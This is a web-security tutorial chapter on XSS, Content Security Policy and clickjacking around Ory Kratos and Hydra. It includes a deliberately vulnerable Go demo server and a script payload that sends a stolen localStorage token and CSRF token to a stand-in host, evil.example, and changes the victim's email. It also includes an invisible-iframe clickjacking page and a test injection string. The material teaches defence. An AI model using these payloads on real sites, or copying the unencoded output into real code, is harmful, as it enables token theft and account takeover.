#iam-ory #web-security #kratos

# XSS, clickjacking and CSP

> [!abstract] What you will learn
> - What cross-site scripting (XSS) is, its three forms, and why it is the attack that defeats every token-storage strategy and every CSRF defence.
> - Exactly what an injected script can and cannot do to `localStorage` tokens, `HttpOnly` cookies and CSRF tokens, shown in a real browser.
> - How to prevent XSS: context-aware output encoding, safe DOM sinks, sanitisation, and frameworks used correctly.
> - What a Content Security Policy (CSP) is, how a nonce-based strict policy works, and how violation reports tell you it is working.
> - What clickjacking is, why login and consent pages are prime targets, and how `frame-ancestors` stops it.
> - Which of these protections Ory provides, and which are yours to add in front of Kratos, Hydra and your login UI.

## The problem

Every defence in the previous chapters assumes that only your own code runs on your origin. Cookies are `HttpOnly` so scripts cannot read them, but that only matters if hostile scripts are around. Cross-site request forgery (CSRF) tokens work because other sites cannot read your pages, but a script running *on* your pages can. Tokens kept in JavaScript memory are safe from other origins, and not from code on the same one.

Cross-site scripting breaks that assumption. If Mallory can get her JavaScript to run in a page on `app.example.com`, the browser treats it exactly like your code: same origin, same cookies attached to its requests, same access to the DOM and storage. OWASP's (Open Worldwide Application Security Project) CSRF cheat sheet says it directly: "Cross-Site Scripting (XSS) can defeat all CSRF mitigation techniques!" This chapter shows what that means for identity data, how to prevent it, and how a Content Security Policy limits the damage when prevention fails. It also covers clickjacking, the related attack where Mallory does not inject code but tricks Asha into clicking your real page inside hers.

## XSS in three forms

| Form | Where the payload comes from | Example |
|---|---|---|
| **Reflected** | The request itself, echoed into the response | `/search?q=<script>…</script>` rendered as "Results for: …" without encoding. Mallory sends Asha the link. |
| **Stored** | Data the application saved earlier | A display name, comment or support ticket containing markup, rendered later to other users, including admins |
| **DOM-based** | Client-side code moving data into a dangerous sink | `element.innerHTML = location.hash.slice(1)`; the server never sees the payload |

In identity systems the dangerous spots are predictable: login and error pages that echo a username or an error message, `return_to` and `redirect_uri` values reflected into links or scripts, display names and profile fields shown in admin consoles, OAuth client names and logos rendered on consent screens, and email templates.

## What an injected script can do

Once Mallory's script runs on your origin, it can:

- **Read any token JavaScript can read**: `localStorage`, `sessionStorage`, IndexedDB, JavaScript variables, and the page's DOM (CSRF tokens in hidden fields, data embedded in the page). It can send them to her server.
- **Act as the user**: any request it makes to your origin carries the user's cookies automatically, including `HttpOnly` ones, and passes `Origin`, `SameSite` and `Sec-Fetch-Site` checks, because it really is same-origin.
- **Change what the user sees**: show a fake login form on your real domain, rewrite links, or alter a payment destination.
- **Persist**: register a service worker, or write to storage that your own code later trusts.

What it cannot do: read an `HttpOnly` cookie's value. That limits the damage to "while the page is open" for cookie sessions, instead of "forever, from anywhere" for a stolen bearer token. The difference matters, and the demo below makes it concrete. NIST (the US National Institute of Standards and Technology) says session secrets "SHOULD NOT be placed in insecure locations (e.g., HTML5 Local Storage) due to the potential exposure of local storage to cross-site scripting (XSS) attacks" ([SP 800-63B-4 §5.1](https://pages.nist.gov/800-63-4/sp800-63b.html#bindings)), and OWASP's session cheat sheet: "Do not store authentication tokens, session IDs, JWTs, refresh tokens, or any credential in localStorage or sessionStorage. These APIs are accessible to any JavaScript executing in the origin, so a single XSS vulnerability discloses every token" ([OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)). Where tokens should live instead is the subject of [[10 - Tokens vs Sessions]].

## Preventing XSS

OWASP's guidance ([XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)) comes down to a few rules: "Prefer safe APIs that treat data as text. When inserting data into a context that interprets syntax, use the appropriate context-specific output encoding. When an application needs to accept user-authored HTML, use a maintained HTML sanitizer. Input validation can enforce expected formats, but it does not replace these protections."

- **Encode for the context.** HTML text, HTML attributes, JavaScript strings, CSS and URLs each need a different encoding, because "browsers parse HTML, JS, URLs, and CSS differently". In Go, `html/template` does this automatically per context; `text/template` and `fmt.Fprintf` into HTML do not, which is exactly the bug in the demo below.
- **Use safe sinks.** `textContent` instead of `innerHTML`; `setAttribute` on safe attributes; never `eval`, `new Function`, `document.write` or `setTimeout` with strings.
- **Validate URLs before putting them in `href` or `src`**: allow only `https:` (and perhaps `mailto:`), never `javascript:` or `data:`. This is where `return_to` values bite ([[08 - Open Redirects, Fixation, Hijacking and Replay]]).
- **Sanitise user-authored HTML** with a maintained sanitiser, never with your own regular expressions.
- **Know your framework's escape hatches.** OWASP lists React's `dangerouslySetInnerHTML`, Angular's `bypassSecurityTrustAs*`, Lit's `unsafeHTML` and others. They are where XSS comes back.

## Content Security Policy

A **Content Security Policy** (CSP) is a response header that tells the browser which scripts, styles, frames and other resources a page may load and run. It is specified in [Content Security Policy Level 3](https://w3c.github.io/webappsec-csp/) (W3C Editor's Draft, 11 November 2026 at the time of reading), which is explicit about its role: "CSP is not intended as a first line of defense against content injection vulnerabilities. Instead, CSP is best used as defense-in-depth. It reduces the harm that a malicious injection can cause, but it is not a replacement for careful input validation and output encoding."

The policy that resists XSS well is a **strict, nonce-based policy**:

```http
Content-Security-Policy: script-src 'nonce-R4nd0mPerResponse' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

- `script-src 'nonce-…'`: only `<script>` elements that carry `nonce="R4nd0mPerResponse"` run. The server generates a new random nonce for every response and puts it on its own script tags. An injected `<script>` has no nonce (Mallory cannot predict it), so it does not run. Inline event handlers (`onclick=…`) and `javascript:` URLs are blocked too.
- `'strict-dynamic'`: scripts that a nonced script loads (for example through `document.createElement('script')`) are trusted as well, so you do not need to list every content delivery network (CDN). The CSP Level 3 changes section describes it as allowing "script which executes on a page to load more script via non-'parser-inserted' script elements" ([§8.2](https://w3c.github.io/webappsec-csp/#strict-dynamic-usage)).
- `object-src 'none'` disables plugins, and `base-uri 'none'` stops an injected `<base>` tag from redirecting your relative script URLs.

Two cautions from the specification. Nonces must be unpredictable and fresh per response; a static nonce is no nonce. And CSP has known bypasses such as **dangling markup**, where an injection just before a legitimate nonced script reuses its nonce ([§7.2 Nonce Hijacking](https://w3c.github.io/webappsec-csp/#security-nonce-hijacking)). An allow-list policy such as `script-src 'self' https://cdn.example.net` is much weaker than a nonce-based one: any script endpoint on an allowed host that reflects input, or any old library with a known gadget there, becomes a bypass.

**Reporting.** A policy can ask the browser to report violations, which tells you both that the policy is blocking attacks and that it is breaking your own pages. `report-uri` is the older mechanism, deprecated "in favor of the new report-to directive, which relies on [REPORTING] as infrastructure", but still sent by Chrome 148, as the demo shows. Roll out a new policy with `Content-Security-Policy-Report-Only` first, collect reports, fix your pages, then enforce.

> [!question] Verify against current documentation
> Trusted Types (`require-trusted-types-for 'script'`), which forces DOM sinks such as `innerHTML` to accept only vetted values, is the strongest defence against DOM-based XSS, but browser support differs and changes. Check current support before relying on it.

## Clickjacking

**Clickjacking** (also called UI redressing) does not inject code. Mallory's page loads your real page in an invisible iframe, positioned so that Asha's click on "Claim your prize" lands on your "Delete account", "Allow access" or "Add this payment method" button. Asha is authenticated, the click is genuine, and the request is same-origin. Every CSRF defence passes.

Identity pages are prime targets: OAuth consent screens ("Allow `evil-app` to read your email"), account-linking and "connect your GitHub" buttons, multi-factor authentication (MFA) enrolment and removal, security settings, and admin actions.

The defence is to forbid framing: CSP's `frame-ancestors` directive, which "restricts the URLs which can embed the resource using frame, iframe, object, or embed" ([CSP3 §6.4.2](https://w3c.github.io/webappsec-csp/#directive-frame-ancestors)). `frame-ancestors 'none'` forbids all framing; `frame-ancestors 'self'` allows only your own origin. The older `X-Frame-Options: DENY` or `SAMEORIGIN` header, defined in the HTML standard, does the same job for old browsers. CSP3 explains the relation: `'none'` "is roughly equivalent to that header's `DENY`, and 'self' to that header's `SAMEORIGIN`", and when an enforced policy contains `frame-ancestors`, `X-Frame-Options` is ignored ([§6.4.2.2](https://w3c.github.io/webappsec-csp/#frame-ancestors-and-frame-options)). `frame-ancestors` cannot be set through a `<meta>` tag; it must be a response header.

## Seeing it: one XSS payload, with and without CSP

The program below serves `app.example.com` with a deliberately vulnerable search page that echoes `q` without encoding, a `/settings` page, and a `POST /api/email` endpoint protected by a session cookie and a synchronizer CSRF token. At login, the app stores an access token in `localStorage` (a common single-page-app pattern) and sets an `HttpOnly` session cookie. `evil.example` serves Mallory's collector and a page that frames `/settings` invisibly. With `mode=csp`, every app response carries a strict nonce-based CSP with `frame-ancestors 'none'` and a report endpoint.

The payload, sent to Asha as a search link:

```html
<script>
const t = document.querySelector("[name=csrf]").value;
fetch("https://evil.example:9405/collect?ls=" + encodeURIComponent(localStorage.access_token) +
  "&cookie=" + encodeURIComponent(document.cookie || "(empty)") + "&csrf=" + t, {mode: "no-cors"});
fetch("/api/email", {method: "POST", body: new URLSearchParams({email: "mallory@evil.example", csrf: t})});
</script>
```

`main.go` (Go 1.27.4, standard library only):

```go
package main

import (
	"crypto/rand"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"strings"
)

var logger = log.New(os.Stdout, "", 0)

const csrfToken = "csrf-7f3a9c"

func csp(w http.ResponseWriter, r *http.Request) string {
	nonce := rand.Text()
	if r.URL.Query().Get("mode") == "csp" {
		w.Header().Set("Content-Security-Policy", fmt.Sprintf(
			"script-src 'nonce-%s' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; report-uri /csp-report", nonce))
	}
	return nonce
}

func app(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/html")
	nonce := csp(w, r)
	switch r.URL.Path {
	case "/login":
		http.SetCookie(w, &http.Cookie{Name: "__Host-sid", Value: "asha-session", Path: "/", Secure: true,
			HttpOnly: true, SameSite: http.SameSiteLaxMode, MaxAge: 3600})
		fmt.Fprintf(w, `<script nonce="%s">localStorage.setItem("access_token", "eyJhbGciOiJSUzI1NiJ9.asha-access-token");
location = %q;</script>`, nonce, r.URL.Query().Get("go"))
	case "/search":
		q := r.URL.Query().Get("q")
		fmt.Fprintf(w, `<form id="email"><input type="hidden" name="csrf" value="%s"></form>
<p>Results for: %s</p>
<script nonce="%s">document.body.dataset.appScript = "ran";</script>`, csrfToken, q, nonce)
	case "/settings":
		fmt.Fprint(w, `<h1>Delete my account</h1><button>Delete</button>`)
	case "/api/email":
		_, err := r.Cookie("__Host-sid")
		r.ParseForm()
		ok := err == nil && r.PostForm.Get("csrf") == csrfToken
		logger.Printf("[app]     POST /api/email cookie=%v csrf_ok=%v -> email changed to %q: %v", err == nil, ok, r.PostForm.Get("email"), ok)
	case "/csp-report":
		body, _ := io.ReadAll(r.Body)
		s := string(body)
		pick := func(k string) string {
			_, rest, found := strings.Cut(s, `"`+k+`":"`)
			if !found {
				return ""
			}
			v, _, _ := strings.Cut(rest, `"`)
			return v
		}
		doc, _, _ := strings.Cut(pick("document-uri"), "?")
		logger.Printf("[app]     CSP report: violated=%s blocked=%s page=%s", pick("violated-directive"), pick("blocked-uri"), doc)
	}
}

func evil(w http.ResponseWriter, r *http.Request) {
	switch r.URL.Path {
	case "/collect":
		logger.Printf("[evil]    GET /collect %s", r.URL.RawQuery)
	case "/frame":
		w.Header().Set("Content-Type", "text/html")
		fmt.Fprintf(w, `<p>Click to win!</p><iframe src="https://app.example.com:9405/settings?mode=%s"
style="opacity:0.01;position:absolute;top:0;left:0"></iframe>`, r.URL.Query().Get("mode"))
	}
}

func main() {
	ln, err := net.Listen("tcp", "127.0.0.1:9405")
	if err != nil {
		log.Fatal(err)
	}
	h := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		host, _, _ := net.SplitHostPort(r.Host)
		if r.URL.Path == "/favicon.ico" {
			http.NotFound(w, r)
			return
		}
		if host == "evil.example" {
			evil(w, r)
			return
		}
		if r.URL.Path == "/settings" {
			logger.Printf("[app]     GET /settings Sec-Fetch-Dest=%s", r.Header.Get("Sec-Fetch-Dest"))
		}
		app(w, r)
	})
	srv := &http.Server{Handler: h, ErrorLog: log.New(io.Discard, "", 0)}
	log.Fatal(srv.ServeTLS(ln, "cert.pem", "key.pem"))
}
```

> [!warning] Toy code
> `/search` writes `q` into HTML with `fmt.Fprintf`, which is the vulnerability. `html/template` would have encoded it. The CSRF token is a constant to keep the demo short.

`run.sh` (throwaway certificate pinned by public key, as in earlier chapters):

```bash
#!/usr/bin/env bash
set -u
cd "$(dirname "$0")"
openssl x509 -in cert.pem -noout -checkend 600 >/dev/null 2>&1 || openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -days 7 -subj "/CN=xss demo" \
  -addext "subjectAltName=DNS:app.example.com,DNS:evil.example" -keyout key.pem -out cert.pem 2>/dev/null
SPKI=$(openssl x509 -in cert.pem -pubkey -noout | openssl pkey -pubin -outform der | openssl dgst -sha256 -binary | base64)
enc() { python3 -c 'import sys,urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$1"; }
chrome() {
  local profile; profile=$(mktemp -d -p "$PWD")
  google-chrome --headless=new --disable-gpu --no-first-run --user-data-dir="$profile" \
    --host-resolver-rules="MAP app.example.com 127.0.0.1, MAP evil.example 127.0.0.1" \
    --ignore-certificate-errors-spki-list="$SPKI" --virtual-time-budget=6000 --dump-dom "$1" 2>/dev/null \
    | grep -o 'data-app-script="[a-z]*"' || echo "(app script did not run)"
  rm -rf "$profile"
}
PAYLOAD='<script>
const t = document.querySelector("[name=csrf]").value;
fetch("https://evil.example:9405/collect?ls=" + encodeURIComponent(localStorage.access_token) +
  "&cookie=" + encodeURIComponent(document.cookie || "(empty)") + "&csrf=" + t, {mode: "no-cors"});
fetch("/api/email", {method: "POST", body: new URLSearchParams({email: "mallory@evil.example", csrf: t})});
</script>'
go build -o xssdemo . || exit 1
: > server.log
./xssdemo >> server.log 2>&1 &
SERVER=$!
sleep 1
for mode in none csp; do
  echo "== mode=$mode: Asha logs in, then follows Mallory's link to /search?q=<payload>"
  SEARCH="/search?mode=$mode&q=$(enc "$PAYLOAD")"
  chrome "https://app.example.com:9405/login?mode=$mode&go=$(enc "$SEARCH")"
  sleep 1; cat server.log; : > server.log
  echo "== mode=$mode: Mallory frames /settings invisibly on evil.example"
  chrome "https://evil.example:9405/frame?mode=$mode" >/dev/null
  sleep 1; cat server.log; : > server.log
done
kill $SERVER; wait $SERVER 2>/dev/null
```

Output (Google Chrome 148.0.7778.178, Go 1.27.4, captured 2026-11-29; two consecutive runs produced identical output):

```text
== mode=none: Asha logs in, then follows Mallory's link to /search?q=<payload>
data-app-script="ran"
[app]     POST /api/email cookie=true csrf_ok=true -> email changed to "mallory@evil.example": true
[evil]    GET /collect ls=eyJhbGciOiJSUzI1NiJ9.asha-access-token&cookie=(empty)&csrf=csrf-7f3a9c
== mode=none: Mallory frames /settings invisibly on evil.example
[app]     GET /settings Sec-Fetch-Dest=iframe
== mode=csp: Asha logs in, then follows Mallory's link to /search?q=<payload>
data-app-script="ran"
[app]     CSP report: violated=script-src-elem blocked=inline page=https://app.example.com:9405/search
== mode=csp: Mallory frames /settings invisibly on evil.example
[app]     GET /settings Sec-Fetch-Dest=iframe
[app]     CSP report: violated=frame-ancestors blocked=https://app.example.com:9405/ page=https://app.example.com:9405/
```

### Reading the output

**Without CSP (`mode=none`), one link did all of this:**

- `ls=eyJhbGciOiJSUzI1NiJ9.asha-access-token`: the access token in `localStorage` went to Mallory's server. She can now use it from her own machine, with no browser involved, until it expires.
- `cookie=(empty)`: `document.cookie` did not include `__Host-sid`, because it is `HttpOnly`. The session cookie itself did not leak.
- `csrf=csrf-7f3a9c` and `POST /api/email cookie=true csrf_ok=true -> email changed`: the script read the CSRF token from the page and made a same-origin request; the browser attached the `HttpOnly` cookie automatically. Both the CSRF defence and `HttpOnly` were irrelevant to this action. Changing the account email is the first step of an account takeover via password reset.
- `data-app-script="ran"`: the app's own script ran as normal. Nothing visible told Asha anything had happened.
- **Framing:** `GET /settings Sec-Fetch-Dest=iframe` and nothing else. The settings page loaded inside Mallory's invisible iframe, ready to receive Asha's click.

**With CSP (`mode=csp`):**

- The app's own nonced script still ran (`data-app-script="ran"`), so the page works.
- The injected script did not run: no `/collect` request, no `POST /api/email`. Instead the browser sent a report: `violated=script-src-elem blocked=inline`. The XSS bug is still there, and the report is your signal to find and fix it.
- **Framing:** the browser fetched `/settings` (the request still arrives, `Sec-Fetch-Dest=iframe`), then refused to render it and reported `violated=frame-ancestors`. Mallory's overlay contains an empty frame.

Note what CSP did not do: it did not stop the request to `/search` with the payload, and it would not help at all if the injection were in a place where your own nonced script uses the data unsafely (DOM XSS through a trusted script), or if an attacker found a script gadget. It limits the damage; encoding prevents the bug.

## Why XSS defeats token storage

| Where the token lives | What an XSS payload does |
|---|---|
| `localStorage` or `sessionStorage` | Reads it and sends it away; Mallory replays it from anywhere until expiry (demo: `ls=…`) |
| A JavaScript variable or closure | Harder to reach, but the script can hook `fetch`, patch prototypes, or wait for your code to use the token. Treat it as readable |
| An `HttpOnly` cookie | Cannot read it, but uses it: every request the script makes carries it (demo: `cookie=true`) |
| A backend-for-frontend (BFF) holding the token server-side | Cannot read the token; can make the BFF call APIs on the user's behalf while the page is open |

No storage choice makes XSS harmless. What the choice changes is whether the attacker walks away with a credential that works elsewhere and later (`localStorage`), or only gets to act through the victim's open browser (`HttpOnly` cookie or BFF). That difference is why the token-storage advice in [[10 - Tokens vs Sessions]] points to cookies and BFFs, and why this chapter's defences (encoding, then CSP) come first.

## What each party trusts

| Party | Trusts | Must not trust |
|---|---|---|
| The browser | Every script that runs in a page as that page's origin; the CSP header as the page's own policy | Nothing it can detect; it cannot tell your script from Mallory's without CSP |
| Your server | That it encodes every dynamic value for its context | Any value from the request, the database or another service, when rendering HTML |
| Your login and consent pages | That they are displayed at the top level, unframed | That a click on them reflects a user's informed intent, unless framing is forbidden |

## How it looks in Ory

Neither Kratos nor Hydra renders your login pages. Kratos returns flow data (as JSON, or by redirecting the browser to your UI), and Hydra redirects to your login and consent apps. The HTML the user sees, and therefore almost all of the XSS and clickjacking surface, belongs to the UI.

- **No security headers from Ory itself.** A search of the v26.2.0 source of Kratos and Hydra found no code that sets `Content-Security-Policy`, `frame-ancestors` or `X-Frame-Options`. Their responses are mostly JSON and redirects, where these headers matter less, but it means framing protection and CSP are entirely up to your UI and your proxy.
- **The reference UIs.** A search of Ory's reference UIs (`kratos-selfservice-ui-node` at version 0.23.10, commit `dcb0111`, and `hydra-login-consent-node` at 2.4.0-pre.3, both read 2026-11-29) also found no CSP or framing headers. If you deploy them as-is, add the headers at the proxy.
- **Kratos UI nodes carry user-controlled text.** Flow UI messages, identity traits shown in settings, and OpenID Connect (OIDC) provider data (names, pictures) end up in your templates. Render them with an auto-escaping template engine, and never put trait values into `innerHTML`.
- **Hydra's consent screen shows client-controlled data**: `client_name`, `logo_uri`, `policy_uri`, `tos_uri`. If dynamic client registration is enabled, those come from whoever registered the client. Encode them, validate URLs to `https:`, and treat the consent page as the highest-value clickjacking target you have: `frame-ancestors 'none'` on it, always.

> [!danger] Production-critical
> Put `Content-Security-Policy: frame-ancestors 'none'` (plus `X-Frame-Options: DENY` for old browsers) on every login, registration, settings, recovery, MFA and consent page, and a strict nonce-based `script-src` on the UI. With Envoy Gateway in the homelab, response headers can be added in one place for all of these routes; the capstone's security review lists these headers as a required control ([[11 - Capstone Security Review and Threat Model]]).

## In the homelab

The main site already sends `content-security-policy: frame-ancestors 'none'`, `x-frame-options: DENY`, `x-content-type-options: nosniff` and `referrer-policy: strict-origin-when-cross-origin` (checked with `curl -sI https://sanskararora.in/` on 2026-11-29), so framing protection is a known pattern there. It sends no `script-src` policy, which is fine for a static site. The capstone's Kratos UI and consent app need the same headers, plus a nonce-based `script-src`. Grafana and Airflow ship their own policies, which you should inspect before putting them behind Kratos: once one Kratos session opens every tool, an XSS bug in any of them becomes a way to act as an administrator in all of them through the shared session.

## Failure modes

| Symptom | Likely cause |
|---|---|
| Tokens show up in someone else's requests | Token in `localStorage` plus an XSS bug anywhere on the origin |
| Account settings changed "by the user" with valid CSRF tokens | XSS acting through the user's session |
| CSP enabled but injected scripts still run | `'unsafe-inline'` in `script-src`, a static nonce, an allow-listed host with a reflecting endpoint, or a missing `base-uri` |
| CSP breaks your own pages | Inline scripts or event handlers without nonces; roll out with `Report-Only` first |
| Pages can be framed despite `frame-ancestors` | Set via `<meta>` (ignored for this directive), or missing on some routes (error pages, redirects to the UI) |
| Consent granted that users do not remember granting | Clickjacking on the consent page |
| XSS only for some users | Stored XSS in a field only shown in some views, such as an admin console showing user display names |

## Debugging

- **DevTools console** shows every CSP violation, naming the directive and the blocked resource. During rollout, collect reports centrally (`report-to` or `report-uri`) and watch for new violation sources after each deployment.
- **Check headers on every route**, including error pages and redirects: `curl -sI https://auth.example.com/login | grep -i -E 'content-security|x-frame'`.
- **Test framing directly**: a one-line HTML file with `<iframe src="https://auth.example.com/consent?…">` opened from another origin. A blank frame and a console message about `frame-ancestors` is success.
- **Search templates for unescaped output**: in Go, `text/template` or `fmt` writing HTML, `template.HTML(...)` conversions; in JavaScript, `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`.
- **Test with a harmless payload** in every input that is displayed somewhere: `"><img src=x onerror=alert(1)>` in a display name, then view it in every screen, including admin and email views.

## When to use what

| Protection | Use |
|---|---|
| Context-aware output encoding (`html/template`, framework defaults) | Always, everywhere |
| HTML sanitiser | Only where users may author HTML |
| Strict nonce-based CSP (`script-src 'nonce-…' 'strict-dynamic'; object-src 'none'; base-uri 'none'`) | Every application page, especially login, consent and admin |
| `frame-ancestors 'none'` plus `X-Frame-Options: DENY` | Every page that is not meant to be embedded, which for identity pages is all of them |
| `frame-ancestors 'self' https://partner.example.net` | Only for pages deliberately designed to be embedded, and never for consent or credential pages |
| `HttpOnly` session cookies and a BFF instead of `localStorage` tokens | Every browser app ([[10 - Tokens vs Sessions]]) |

## Key takeaways

- XSS runs the attacker's code as your origin: it reads anything JavaScript can read, including CSRF tokens and `localStorage` tokens, and acts as the user with every cookie attached. It defeats every CSRF defence.
- `HttpOnly` stops the session cookie from being stolen, not from being used. Tokens in `localStorage` are stolen outright.
- Prevent XSS with context-aware encoding, safe DOM sinks, URL validation and sanitisers. Frameworks help until you use their escape hatches.
- A strict nonce-based CSP stops injected scripts from running and reports the attempt. It is defence in depth, not a substitute for encoding.
- Clickjacking turns a genuine click on your real page into an unintended action. `frame-ancestors 'none'` (with `X-Frame-Options: DENY` as a fallback) stops it, and must be a response header.
- Kratos, Hydra and Ory's reference UIs set no CSP or framing headers in the versions read. Login, consent and settings pages need them, added by your UI or your proxy.

## Common misconceptions

- **"`HttpOnly` cookies make XSS harmless."** The script cannot read the cookie but every request it sends carries it.
- **"CSRF tokens protect against XSS."** XSS reads the token from the page.
- **"Storing the token in memory instead of `localStorage` solves XSS."** It removes the easiest theft. A script on the page can still intercept or use it.
- **"We have a CSP, so XSS is handled."** Weak policies (`'unsafe-inline'`, broad allow-lists) stop little, and even strict ones are defence in depth.
- **"Clickjacking needs an XSS bug."** It needs only a page that can be framed.
- **"React prevents XSS."** It encodes text by default. `dangerouslySetInnerHTML`, `javascript:` URLs in older versions, and DOM manipulation outside React do not.

## Self-check questions

1. In the demo without CSP, which three pieces of information or capability did the payload obtain, and which one did `HttpOnly` protect?
2. Why did the CSRF token not stop the email change?
3. How does a nonce-based CSP stop an injected `<script>` but allow the application's own script?
4. Why is `script-src 'self' https://cdn.example.net` weaker than a nonce-based policy?
5. Describe a clickjacking attack on an OAuth consent page, and the exact header that prevents it.
6. A team says "Kratos handles security headers for us". What would you check?

> [!success]- Answers
> 1. It stole the access token from `localStorage`, read the CSRF token from the page, and made an authenticated request that changed the account email. `HttpOnly` protected the session cookie's value: `document.cookie` came back empty.
> 2. The script ran on the app's own origin, so it could read the token from the hidden field and include it, and its request was same-origin, so it passed every origin-based check and carried the session cookie.
> 3. The server puts a fresh random nonce in the CSP header and on its own script tags in the same response. The browser runs only scripts whose nonce matches. The attacker's injected script has no nonce (it could not predict the value), so it is blocked.
> 4. Any script that can be loaded from those hosts is trusted, including old libraries with known gadgets and any endpoint on them that reflects input as JavaScript (JSONP-style). The attacker does not need to inject inline code; they load an allowed script that does their bidding.
> 5. Mallory's page loads the consent page for her malicious client in an invisible iframe and positions it so that a click on her decoy button lands on "Allow". Asha, logged in, grants the client access. `Content-Security-Policy: frame-ancestors 'none'` on the consent page (plus `X-Frame-Options: DENY` for old browsers) makes the browser refuse to render it in a frame.
> 6. That Kratos and Hydra set no CSP or framing headers in v26.2.0, so the UI or the proxy must; then check with curl every login, registration, settings, recovery, verification, MFA and consent route, including error pages, for `frame-ancestors` and a strict `script-src`, and check that the UI escapes trait values and provider data.

## Exercises

1. Fix the demo's XSS bug by rendering `/search` with `html/template`. Keep CSP off, rerun, and confirm that the payload appears as text and nothing reaches `/collect`.
2. Change the CSP to `script-src 'self' 'unsafe-inline'` and rerun. Explain the result.
3. Add `Content-Security-Policy-Report-Only` with the strict policy instead of the enforcing header, rerun, and compare: what happens to the attack, and what arrives at `/csp-report`?
4. Run Ory's reference UI (`kratos-selfservice-ui-node`) locally in [[Lab 07 - Kratos End to End]], capture its response headers with curl, and write the Envoy Gateway configuration (or reverse-proxy configuration) that adds `frame-ancestors 'none'`, `X-Frame-Options: DENY` and `Referrer-Policy: no-referrer` to all of its routes.

## What changed in your mental model?

Before: XSS is one vulnerability among many, `HttpOnly` cookies neutralise it, and CSP is a box to tick. After: XSS is the attack that turns every other defence off, because the attacker's code becomes your code. Storage choices only decide whether the attacker walks away with a reusable credential or has to act through the victim's open page. Prevention is encoding. A strict nonce-based CSP contains what slips through and tells you about it. Clickjacking needs no bug at all, only a frameable page, so identity pages must forbid framing.

## Can you explain this to a teammate?

A teammate wants to keep the SPA's access token in `localStorage` because "we have `HttpOnly` cookies for the session anyway, and CSRF tokens everywhere". Using the four log lines from the demo's `mode=none` run, explain in two minutes what one XSS bug would cost them, and what to change.

## Red-team this design

> A single-page app stores the OAuth access and refresh tokens in `localStorage`. It renders user display names with `innerHTML` "so that emoji work". Its CSP is `script-src 'self' https://cdn.jsdelivr.net 'unsafe-inline'`. The OAuth consent page, served by the same SPA, has no framing headers. The support console shows customer display names to staff. Error messages from the login API are inserted into the page as HTML.

What can go wrong?

> [!success]- Discussion
> - **Stored XSS through display names:** `innerHTML` executes markup in names. Every viewer runs the attacker's script, including support staff in the console, who usually have more privileges than customers.
> - **Tokens in `localStorage`:** the first XSS takes the access token and the refresh token, so Mallory keeps minting access tokens long after the user closes the tab ([[05 - Refresh Tokens and Rotation]]).
> - **The CSP stops nothing:** `'unsafe-inline'` allows injected inline scripts, and allow-listing a public CDN lets an attacker load any package published there. Use nonces and `'strict-dynamic'`, without `'unsafe-inline'`.
> - **Frameable consent page:** clickjacking can make users grant access to an attacker's client. Add `frame-ancestors 'none'`.
> - **Error messages as HTML:** a reflected XSS vector on the login page, the page where users type passwords. Insert messages with `textContent`.
> - **Blast radius:** the SPA, the consent page and the support console share one origin and one token store, so one bug anywhere compromises all of them.

## Common interview and system-design question

*"How do you protect a web application's users against XSS, and where should a single-page app (SPA) keep its tokens?"* A strong answer starts with prevention (context-aware encoding via the framework, safe DOM sinks, URL validation, sanitisation for user HTML, auditing escape hatches), adds a strict nonce-based CSP with `object-src 'none'`, `base-uri 'none'` and reporting, rolled out in report-only mode first, and `frame-ancestors 'none'` against clickjacking. On storage, it explains that XSS can use any token the page can use, so the goal is to keep long-lived credentials out of JavaScript: `HttpOnly` cookies or a backend-for-frontend holding OAuth tokens server-side, short access-token lifetimes, and refresh token rotation. Strong candidates point out that CSRF defences do not help against XSS, and that consent and login pages are the highest-value targets.

## What to build next

Keep the demo and do exercise 4 for real in [[Lab 07 - Kratos End to End]]: the reference UI with proper headers is the starting point for the capstone's login pages. Then read [[08 - Open Redirects, Fixation, Hijacking and Replay]], which covers the `return_to` and redirect values that so often become the XSS or phishing vector in identity flows.

**Next:** [[08 - Open Redirects, Fixation, Hijacking and Replay]]
